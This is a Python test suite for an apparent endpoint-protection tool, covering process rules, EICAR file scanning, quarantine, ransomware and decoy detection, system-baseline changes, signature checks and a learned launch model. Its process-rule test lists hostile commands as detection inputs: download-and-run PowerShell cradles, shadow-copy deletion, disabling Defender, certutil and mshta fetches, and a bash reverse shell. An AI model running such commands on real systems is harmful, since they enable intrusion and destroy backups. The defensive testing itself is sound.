import os
import random
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import ai
import pcguard as pg

# Assembled at run time so antivirus software does not flag this test file.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-" + "ANTIVIRUS-TEST-FILE!$H+H*").encode()


class Base(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.dir = Path(temp.name) / "docs"
        self.dir.mkdir()
        patch = mock.patch.object(pg, "DATA", Path(temp.name) / "data")
        patch.start()
        self.addCleanup(patch.stop)
        self.alerts = []
        self.scanner = pg.Scanner()
        self.scanner.engine = None

    def alert(self, severity, kind, message, **_):
        self.alerts.append((severity, kind, message))

    def severities(self):
        return [a[0] for a in self.alerts]


class ProcessRules(unittest.TestCase):
    def judge(self, name, command, exe="", parent=""):
        return [severity for severity, _ in pg.judge_process(name, exe, command, parent)]

    def test_bad(self):
        for command in [
            "powershell.exe -nop -w hidden -enc " + "QUJD" * 20,
            "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x/a')",
            "powershell iwr http://x/a | iex",
            "vssadmin.exe delete shadows /all /quiet",
            "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
            "mshta.exe https://x/a.hta",
            "certutil.exe -urlcache -f http://x/a a.exe",
            "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'",
        ]:
            self.assertIn("HIGH", self.judge("x", command), command)

    def test_normal(self):
        for command in [
            "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\tools\\build.ps1",
            "powershell -Command Get-ChildItem", "vssadmin list shadows",
            "python -m http.server", "rundll32.exe shell32.dll,Control_RunDLL", "certutil -hashfile a.iso SHA256",
        ]:
            self.assertEqual([], self.judge("x", command), command)

    def test_context(self):
        self.assertEqual(["HIGH"], self.judge("cmd.exe", "cmd", parent="WINWORD.EXE"))
        self.assertEqual(["HIGH"], self.judge("svchost.exe", "", exe=r"C:\Users\me\svchost.exe"))
        self.assertEqual([], self.judge("svchost.exe", "", exe=r"C:\Windows\System32\svchost.exe"))


class Files(Base):
    def test_scan(self):
        cases = {"virus.com": (EICAR, "CRITICAL"), "bill.pdf.exe": (b"MZ..", "HIGH"),
                 "photo.jpg": (b"MZ....", "HIGH"), "notes.txt": (b"hello", None), "setup-1.2.exe": (b"MZ..", None)}
        for name, (content, expected) in cases.items():
            (self.dir / name).write_bytes(content)
            result = self.scanner.scan(self.dir / name)
            self.assertEqual(expected, result and result[0], name)

    def test_engine_verdicts(self):
        path = self.dir / "a.exe"
        path.write_bytes(b"MZ")
        self.scanner.engine_path = "engine"
        cases = [("ClamAV", (1, "a.exe: Win.Test FOUND\n"), "Win.Test"), ("ClamAV", (0, "a.exe: OK"), ""),
                 ("ClamAV", (2, "no database"), None),
                 ("Microsoft Defender", (2, "found 1 threats.\nThreat                  : Virus:X\n"), "Virus:X"),
                 ("Microsoft Defender", (2, "CmdTool: Failed with hr = 0x800106ba"), None),
                 ("Microsoft Defender", None, None)]
        for engine, output, expected in cases:
            self.scanner.engine = engine
            with mock.patch.object(pg, "run", return_value=output):
                self.assertEqual(expected, self.scanner.ask_engine(path))

    def test_quarantine_and_restore(self):
        path = self.dir / "virus.com"
        path.write_bytes(EICAR)
        pg.report_file(path, self.scanner, self.alert, block=True)
        self.assertFalse(path.exists())
        (item,) = pg.load_json("quarantine.json", {})
        pg.restore(item)
        self.assertEqual(EICAR, path.read_bytes())

    def test_unconfirmed_file_is_never_moved(self):
        path = self.dir / "bill.pdf.exe"
        path.write_bytes(b"MZ")
        pg.report_file(path, self.scanner, self.alert, block=True)
        self.assertEqual(["HIGH"], self.severities())
        self.assertTrue(path.exists())

    def test_new_download_is_scanned_once_finished(self):
        watch = pg.NewFileWatch([self.dir], self.scanner, self.alert)
        (self.dir / "virus.com").write_bytes(EICAR)
        watch.poll()
        self.assertEqual([], self.alerts)
        watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())


class Ransomware(Base):
    def setUp(self):
        super().setUp()
        for i in range(20):
            (self.dir / f"{i}.pdf").write_bytes(b"%PDF-1.7 text")
        self.watch = pg.RansomwareWatch([self.dir], self.alert)

    def test_normal_work_is_quiet(self):
        for i in range(20):
            (self.dir / f"{i}.pdf").write_bytes(b"%PDF-1.7 edited text")
        for i in range(10):
            (self.dir / f"{i}.pdf").rename(self.dir / f"holiday {i}.pdf")
        self.watch.poll()
        self.assertEqual([], self.alerts)

    def test_scrambled(self):
        for i in range(6):
            (self.dir / f"{i}.pdf").write_bytes(os.urandom(64))
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())

    def test_renamed(self):
        for i in range(12):
            (self.dir / f"{i}.pdf").rename(self.dir / f"{i}.pdf.locked")
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())

    def test_decoy(self):
        (self.dir / pg.CANARY_NAME).write_bytes(b"encrypted")
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())
        pg.cmd_remove_decoys(None)
        self.assertFalse((self.dir / pg.CANARY_NAME).exists())


class SystemChanges(Base):
    def test_new_and_changed(self):
        base = {"cron job": {"a": "1", "b": "1"}}
        with mock.patch.object(pg, "snapshot", return_value={"cron job": {"a": "1", "b": "2", "c": "1"}}):
            pg.compare_system(base, self.alert)
        self.assertEqual(["Changed cron job: b -> 2 (was: 1)", "New cron job: c -> 1"], [a[2] for a in self.alerts])


    def tasks(self, *rows):
        with mock.patch.object(pg, "WINDOWS", True), mock.patch.object(pg, "powershell_json", return_value=[
                {"n": name, "a": action} for name, action in rows]):
            return {"scheduled task": pg.scheduled_tasks()}

    def test_task_with_random_id(self):
        name = r"\SoftLanding\S-1-5-21-1\Refresh-{5b2fa0f6-a9ef-4b83-98fb-b0d616c139%s}"
        base = self.tasks((name % "b8", "Windows component X"), (name % "b9", "Windows component Y"))
        for action, alerts in (("Windows component X", 0), ("evil.exe", 1)):
            now = self.tasks((name % "c1", action))
            with mock.patch.object(pg, "snapshot", return_value=now):
                pg.compare_system(base, self.alert)
            self.assertEqual(alerts, len(self.alerts))
        self.assertIn("evil.exe", self.alerts[0][2])

    def test_store_app_version(self):
        path = '"C:\\Program Files\\WindowsApps\\App_%s_x64__abc\\a.exe" -x'
        self.assertEqual(pg.without_version(path % "1.2.3.0"), pg.without_version(path % "1.3.0.0"))
        for other in (r"C:\Users\me\WindowsApps\App_1.2_x64\a.exe", r"C:\Apps\App_1.2_x64\a.exe"):
            self.assertEqual(other, pg.without_version(other))

    def test_shortcut(self):
        rows = [{"p": "a.LNK", "t": r"C:\P\a.exe", "a": "/q", "w": ""}]
        with mock.patch.object(pg, "powershell_json", return_value=rows) as shell:
            first = pg.describe_shortcuts({"a.LNK": "1" * 64, "b.exe": "2" * 64})
            again = pg.describe_shortcuts({"a.LNK": "3" * 64, "b.exe": "2" * 64})
            pg.describe_shortcuts({"a.LNK": "3" * 64})
        self.assertEqual(first, again)  # same target, so not a change
        self.assertEqual("2" * 64, first["b.exe"])
        self.assertEqual(2, shell.call_count)
        with mock.patch.object(pg, "powershell_json", return_value=None):
            self.assertEqual({"c.lnk": "4" * 64}, pg.describe_shortcuts({"c.lnk": "4" * 64}))

    def test_ports_name_the_service(self):
        def listen(pid, port):
            return mock.Mock(pid=pid, status=pg.psutil.CONN_LISTEN, laddr=mock.Mock(ip="0.0.0.0", port=port))
        with mock.patch.object(pg, "service_names", return_value={5: "DoSvc", 6: "Other"}), \
                mock.patch.object(pg.psutil, "Process") as process, \
                mock.patch.object(pg.psutil, "net_connections", return_value=[listen(5, 7680), listen(6, 7680)]):
            process.return_value.name.return_value = "svchost.exe"
            self.assertEqual({"svchost.exe (Other) on port 7680": ""}, pg.open_ports())

    def test_old_baseline(self):
        old = {"start-up file": {"a.lnk": "1" * 64, "b.exe": "2" * 64}, "open port": {"x": ""}, "scheduled task": {}}
        pg.save_json("baseline.json", old)
        now = {"a.lnk": "runs a.exe", "b.exe": "3" * 64, "new.lnk": "runs evil.exe"}
        with mock.patch.object(pg, "WINDOWS", True), mock.patch.object(pg, "startup_files", return_value=now):
            items = pg.load_baseline(self.alert)
        self.assertEqual({"start-up file": {"a.lnk": "runs a.exe", "b.exe": "2" * 64}}, items)
        pg.save_baseline(items)
        self.alerts.clear()
        self.assertEqual(items, pg.load_baseline(self.alert))
        with mock.patch.object(pg, "snapshot", return_value={"start-up file": now}):
            pg.compare_system(items, self.alert)
        self.assertEqual(2, len(self.alerts))  # b.exe changed, new.lnk added


class AI(Base):
    def launches(self, rng, count):
        apps = [("chrome.exe", r"C:\Program Files\Chrome", "explorer.exe", "--type=renderer --id={}"),
                ("svchost.exe", r"C:\Windows\System32", "services.exe", "-k netsvcs -p -s svc{}"),
                ("winword.exe", r"C:\Program Files\Office", "explorer.exe", "/n report{}.docx"),
                ("python.exe", r"C:\Python", "cmd.exe", "script{}.py --verbose")]
        for _ in range(count):
            name, folder, parent, tail = rng.choice(apps)
            exe = folder + "\\" + name
            yield ai.LaunchLearner.sample(name, exe, f"{exe} {tail.format(rng.randrange(1000))}", parent, False)

    def test_program_launches(self):
        rng = random.Random(1)
        brain = ai.Brain(pg.load_json, pg.save_json, self.alert)
        for sample in self.launches(rng, 600):
            brain.launches.add(sample)
        for i in range(30):  # one-off programs seen while learning must not hide new ones
            brain.launches.add(ai.LaunchLearner.sample(f"tool{i}.exe", rf"C:\Tools\{chr(97 + i % 26)}{i}\tool{i}.exe", f"tool{i}.exe", "explorer.exe", False))
        self.assertFalse(brain.launches.ready())  # a full day has not passed
        brain.launches.started -= ai.MIN_LAUNCH_AGE
        brain.launches.train_if_due()
        false_alarms = sum(brain.launches.judge(s)[0] > 1 for s in self.launches(rng, 1000))
        self.assertLess(false_alarms, 20)
        # A new program from a temporary folder, which no fixed rule calls HIGH.
        odd = ("updater.exe", r"C:\Temp\x\updater.exe", "updater.exe " + "aGVsbG8x" * 20, "winword.exe", True, {})
        brain.launch(*odd)
        brain.report()
        self.assertEqual(["ai"], [a[1] for a in self.alerts])
        plain = ("newapp.exe", r"C:\Apps\newapp.exe", "newapp.exe --verbose", "explorer.exe", False, {})
        brain.launch(*plain)
        brain.report()
        self.assertIn("newapp.exe", self.alerts[-1][2])
        # Once accepted, the same launch is normal.
        pg.cmd_ai(mock.Mock(action="accept"))
        brain.take_accepted()
        self.alerts.clear()
        brain.launch(*odd)
        brain.report()
        self.assertEqual([], self.alerts)
        # Accepting it does not excuse the same program doing something else.
        brain.launch(odd[0], odd[1], "updater.exe https://x/ " + "QUJDRA==" * 90, "cmd.exe", True, {})
        brain.report()
        self.assertEqual(1, len(self.alerts))

    def test_signature_sets_severity(self):
        rng = random.Random(1)
        brain = ai.Brain(pg.load_json, pg.save_json, self.alert)
        for sample in self.launches(rng, 600):
            brain.launches.add(sample)
        brain.launches.started -= ai.MIN_LAUNCH_AGE
        brain.launches.train_if_due()
        encoded = "QUJDRA" * 20
        for name, tail, verdict, expected in [
                ("vssvc.exe", "", "trusted", "INFO"), ("other.exe", "", "signed", "MEDIUM"),
                ("rundll32.exe", "a.dll,Run", "tool", "MEDIUM"), ("mshta.exe", encoded, "tool", "HIGH"),
                ("bad.exe", "", "unsigned", "HIGH"), ("gone.exe", "", "unknown", "HIGH")]:
            exe = rf"C:\New\{name}"
            launch = (name, exe, f"{exe} {tail}", "svchost.exe", False, {"exe": exe, "command": f"{exe} {tail}"})
            self.alerts.clear()
            brain.launch(*launch)
            brain.report(lambda exes: {exe: (verdict, "Some Company")})
            self.assertEqual([expected], self.severities(), name)
            if verdict == "trusted":  # learned: quiet from now on
                brain.launch(*launch)
                self.assertEqual([], brain.pending)
        self.assertEqual(5, len(brain.flagged))


class Signatures(Base):
    MS = "CN=Microsoft Windows, O=Microsoft Corporation, L=Redmond, S=Washington, C=US"

    def test_company(self):
        self.assertEqual("Microsoft Corporation", pg.company(self.MS))
        self.assertEqual("Brother Industries, Ltd.", pg.company('CN="Brother Industries, Ltd.", O="Brother Industries, Ltd.", C=JP'))
        self.assertEqual("Evil", pg.company('CN="x, O=Microsoft Corporation, y", O=Evil, C=US'))
        self.assertEqual("", pg.company(""))

    def test_verdicts(self):
        env = {"SystemRoot": r"C:\WINDOWS", "ProgramFiles": r"C:\Program Files"}
        with mock.patch.dict(os.environ, env):
            for exe, status, subject, expected in [
                    (r"C:\Windows\System32\VSSVC.exe", "Valid", self.MS, "trusted"),
                    (r"C:\Program Files\WindowsApps\X\a.exe", "Valid", self.MS, "trusted"),
                    (r"C:\Windows\System32\rundll32.exe", "Valid", self.MS, "tool"),
                    (r"C:\Windows\Temp\X\DismHost.exe", "Valid", self.MS, "signed"),
                    (r"C:\Users\me\a.exe", "Valid", self.MS, "signed"),
                    (r"C:\Program Files Fake\a.exe", "Valid", self.MS, "signed"),
                    (r"C:\Windows\System32\a.exe", "Valid", "CN=x, O=Evil", "signed"),
                    (r"C:\Windows\System32\a.exe", "HashMismatch", self.MS, "unsigned"),
                    (r"C:\Windows\System32\a.exe", "NotSigned", "", "unsigned")]:
                self.assertEqual(expected, pg.judge_signature(exe, status, subject)[0], exe)

    def test_review_then_accept(self):
        alert = pg.Alerts(notify=False)
        exe = self.dir / "a.exe"
        exe.write_bytes(b"MZ")
        alert("HIGH", "ai", "AI: old version alert", exe=str(exe), parent="svchost.exe", command="a.exe")
        alert("MEDIUM", "ai", "AI: unusual computer activity: disk writing", score=2)
        row = [{"p": str(exe), "s": "NotSigned", "c": ""}]
        with mock.patch.object(pg, "WINDOWS", True), mock.patch.object(pg, "powershell_json", return_value=row), \
                mock.patch("builtins.print") as out:
            pg.review_ai()
            text = "\n".join(str(c.args[0]) for c in out.call_args_list if c.args)
            self.assertIn("CHECK  not validly signed", text)
            self.assertIn("1 program(s) and 1 activity", text)
            pg.cmd_ai(mock.Mock(action="accept"))
            out.reset_mock()
            pg.review_ai()
            self.assertIn("0 program(s) and 0 activity", out.call_args_list[-1].args[0])

    def test_activity_needs_to_last(self):
        rng = random.Random(1)
        normal = lambda: [max(0, rng.gauss(m, s)) for m, s in
                          [(15, 8), (50, 4), (3, 1), (3, 1), (2, 1), (4, 1), (.7, .5), (.3, .3), (2.5, .4)]]
        brain = ai.Brain(pg.load_json, pg.save_json, self.alert)
        for _ in range(ai.MIN_ACTIVITY):
            brain.activity.add(normal())
        brain.activity.train_if_due()
        upload = [20, 50, 8, 3, 11, 4, .7, .3, 2.5]  # about 60 MB/s leaving the computer
        with mock.patch.object(brain.activity, "measure", side_effect=[normal(), upload, normal()] + [upload] * 3):
            for _ in range(5):
                brain.poll(0)
            self.assertEqual([], [a for a in self.alerts if a[1] == "ai" and a[0] != "INFO"])
            brain.poll(0)
        self.assertIn("uploaded", self.alerts[-1][2])


if __name__ == "__main__":
    unittest.main()
